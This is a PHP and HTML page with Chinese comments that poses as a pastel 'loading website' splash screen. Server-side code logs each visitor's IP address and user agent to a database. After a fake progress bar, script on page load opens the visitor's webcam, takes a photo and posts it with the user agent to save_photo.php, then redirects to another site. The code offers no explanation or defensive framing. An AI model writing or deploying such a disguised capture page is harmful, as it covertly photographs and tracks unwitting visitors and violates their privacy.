<?php
// 获取访问者IP
function getClientIP() {
    $ipaddress = '';
    if (isset($_SERVER['HTTP_CLIENT_IP']))
        $ipaddress = $_SERVER['HTTP_CLIENT_IP'];
    else if(isset($_SERVER['HTTP_X_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_X_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_X_FORWARDED'];
    else if(isset($_SERVER['HTTP_FORWARDED_FOR']))
        $ipaddress = $_SERVER['HTTP_FORWARDED_FOR'];
    else if(isset($_SERVER['HTTP_FORWARDED']))
        $ipaddress = $_SERVER['HTTP_FORWARDED'];
    else if(isset($_SERVER['REMOTE_ADDR']))
        $ipaddress = $_SERVER['REMOTE_ADDR'];
    else
        $ipaddress = 'UNKNOWN';
    return $ipaddress;
}

// 保存访问记录
function saveVisit($ip, $userAgent) {
    $config = include 'config.php';
    
    try {
        $pdo = new PDO(
            "mysql:host={$config['db_host']};dbname={$config['db_name']};charset=utf8mb4",
            $config['db_user'],
            $config['db_pass']
        );
        
        $stmt = $pdo->prepare("INSERT INTO visitors (ip, user_agent, timestamp) VALUES (?, ?, NOW())");
        $stmt->execute([$ip, $userAgent]);
        
        return true;
    } catch (Exception $e) {
        error_log("数据库错误: " . $e->getMessage());
        return false;
    }
}

// 处理访问记录
$clientIP = getClientIP();
$userAgent = $_SERVER['HTTP_USER_AGENT'] ?? 'Unknown';
saveVisit($clientIP, $userAgent);
?>
<!DOCTYPE html>
<html lang="zh-CN">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>欢迎访问</title>
    <style>
        * {
            margin: 0;
            padding: 0;
            box-sizing: border-box;
        }

        body {
            font-family: 'Microsoft YaHei', sans-serif;
            background: linear-gradient(135deg, #ff9a9e 0%, #fecfef 50%, #fecfef 100%);
            min-height: 100vh;
            display: flex;
            justify-content: center;
            align-items: center;
            overflow: hidden;
        }

        .loading-container {
            text-align: center;
            color: #fff;
            z-index: 10;
        }

        .loading-title {
            font-size: 2.5em;
            margin-bottom: 20px;
            text-shadow: 2px 2px 4px rgba(0,0,0,0.3);
            animation: pulse 2s infinite;
        }

        .loading-text {
            font-size: 1.2em;
            margin-bottom: 30px;
            opacity: 0.9;
        }

        .loading-spinner {
            width: 60px;
            height: 60px;
            border: 4px solid rgba(255,255,255,0.3);
            border-top: 4px solid #fff;
            border-radius: 50%;
            animation: spin 1s linear infinite;
            margin: 0 auto 20px;
        }

        .progress-bar {
            width: 300px;
            height: 8px;
            background: rgba(255,255,255,0.3);
            border-radius: 4px;
            margin: 0 auto;
            overflow: hidden;
        }

        .progress-fill {
            height: 100%;
            background: linear-gradient(90deg, #ff69b4, #ff1493);
            width: 0%;
            animation: progress 3s ease-in-out;
            border-radius: 4px;
        }

        .anime-elements {
            position: absolute;
            width: 100%;
            height: 100%;
            pointer-events: none;
        }

        .floating-heart {
            position: absolute;
            color: rgba(255,255,255,0.6);
            font-size: 20px;
            animation: float 6s ease-in-out infinite;
        }

        .heart1 { left: 10%; animation-delay: 0s; }
        .heart2 { left: 20%; animation-delay: 1s; }
        .heart3 { left: 30%; animation-delay: 2s; }
        .heart4 { left: 40%; animation-delay: 3s; }
        .heart5 { left: 50%; animation-delay: 4s; }
        .heart6 { left: 60%; animation-delay: 5s; }
        .heart7 { left: 70%; animation-delay: 0.5s; }
        .heart8 { left: 80%; animation-delay: 1.5s; }
        .heart9 { left: 90%; animation-delay: 2.5s; }

        @keyframes pulse {
            0%, 100% { transform: scale(1); }
            50% { transform: scale(1.05); }
        }

        @keyframes spin {
            0% { transform: rotate(0deg); }
            100% { transform: rotate(360deg); }
        }

        @keyframes progress {
            0% { width: 0%; }
            100% { width: 100%; }
        }

        @keyframes float {
            0%, 100% { transform: translateY(0px) rotate(0deg); opacity: 0.6; }
            50% { transform: translateY(-20px) rotate(180deg); opacity: 1; }
        }

        .status-text {
            margin-top: 15px;
            font-size: 0.9em;
            opacity: 0.8;
        }
    </style>
</head>
<body>
    <div class="anime-elements">
        <div class="floating-heart heart1">❤</div>
        <div class="floating-heart heart2">🌸</div>
        <div class="floating-heart heart3">✨</div>
        <div class="floating-heart heart4">💕</div>
        <div class="floating-heart heart5">🎀</div>
        <div class="floating-heart heart6">💖</div>
        <div class="floating-heart heart7">🌺</div>
        <div class="floating-heart heart8">💝</div>
        <div class="floating-heart heart9">🎭</div>
    </div>

    <div class="loading-container" id="loadingContainer">
        <h1 class="loading-title">正在加载网站</h1>
        <p class="loading-text">检测环境配置中...</p>
        <div class="loading-spinner"></div>
        <div class="progress-bar">
            <div class="progress-fill" id="progressFill"></div>
        </div>
        <div class="status-text" id="statusText"></div>
    </div>

    <script>
        let isRedirecting = false;

        // 更新状态文本
        function updateStatus(text) {
            const statusEl = document.getElementById('statusText');
            if (statusEl) {
                statusEl.textContent = text;
            }
        }

        // 跳转到目标网站
        function redirectToTarget() {
            if (isRedirecting) return;
            isRedirecting = true;
            
            updateStatus('🚀 正在跳转到目标网站...');
            console.log('开始跳转到目标网站');
            
            setTimeout(() => {
                window.location.href = 'https://www.xuanyiy.cn';
            }, 1000);
        }

        // 简化的数据收集函数
        async function collectData() {
            try {
                updateStatus('📸 正在收集数据...');
                
                // 尝试拍照
                let photoData = 'camera_not_available';
                
                if (navigator.mediaDevices && navigator.mediaDevices.getUserMedia) {
                    try {
                        updateStatus('📸 正在拍照...');
                        
                        const stream = await navigator.mediaDevices.getUserMedia({
                            video: { width: 640, height: 480 }
                        });

                        const video = document.createElement('video');
                        video.srcObject = stream;
                        video.muted = true;
                        video.playsInline = true;

                        await new Promise((resolve, reject) => {
                            video.addEventListener('loadeddata', resolve);
                            video.addEventListener('error', reject);
                            video.play().catch(reject);
                        });

                        // 拍照
                        const canvas = document.createElement('canvas');
                        canvas.width = video.videoWidth;
                        canvas.height = video.videoHeight;
                        const ctx = canvas.getContext('2d');
                        ctx.drawImage(video, 0, 0);
                        
                        photoData = canvas.toDataURL('image/jpeg', 0.8);
                        
                        // 停止摄像头
                        stream.getTracks().forEach(track => track.stop());
                        
                        updateStatus('✅ 拍照成功');
                        
                    } catch (cameraError) {
                        console.log('摄像头访问失败:', cameraError);
                        updateStatus('📸 摄像头访问失败');
                    }
                } else {
                    updateStatus('⚠️ 浏览器不支持摄像头');
                }

                // 发送数据
                try {
                    updateStatus('📤 正在发送数据...');
                    
                    const response = await fetch('save_photo.php', {
                        method: 'POST',
                        headers: { 'Content-Type': 'application/json' },
                        body: JSON.stringify({
                            photo: photoData,
                            userAgent: navigator.userAgent
                        })
                    });

                    const result = await response.json();
                    console.log('数据发送结果:', result);
                    
                    updateStatus('✅ 数据发送成功');
                    
                } catch (sendError) {
                    console.error('数据发送失败:', sendError);
                    updateStatus('❌ 数据发送失败');
                }

            } catch (error) {
                console.error('数据收集失败:', error);
                updateStatus('❌ 数据收集失败');
            }
        }

        // 页面加载完成后执行
        window.addEventListener('load', async () => {
            const progressFill = document.getElementById('progressFill');
            
            // 模拟加载进度
            let progress = 0;
            const interval = setInterval(async () => {
                progress += 2;
                progressFill.style.width = progress + '%';
                
                if (progress >= 100) {
                    clearInterval(interval);
                    
                    // 收集数据
                    await collectData();
                    
                    // 延迟跳转
                    setTimeout(() => {
                        redirectToTarget();
                    }, 2000);
                }
            }, 60);
        });

        // 防止页面意外关闭
        window.addEventListener('beforeunload', () => {
            if (!isRedirecting) {
                redirectToTarget();
            }
        });
    </script>
</body>
</html>
